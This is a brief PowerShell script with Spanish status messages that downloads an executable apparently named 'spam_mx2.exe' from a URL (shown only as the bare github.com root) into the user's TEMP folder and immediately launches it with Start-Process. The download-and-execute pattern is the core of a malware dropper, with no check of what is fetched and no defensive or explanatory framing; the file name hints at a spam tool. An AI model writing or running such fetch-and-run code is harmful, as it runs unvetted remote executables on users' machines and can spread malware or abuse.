$UrlExe = "https://github.com"
$RutaDestino = Join-Path $env:TEMP "spam_mx2.exe"

Write-Host "Descargando spam_mx2..." -ForegroundColor Cyan
Invoke-WebRequest -Uri $UrlExe -OutFile $RutaDestino

Write-Host "Iniciando..." -ForegroundColor Green
Start-Process -FilePath $RutaDestino
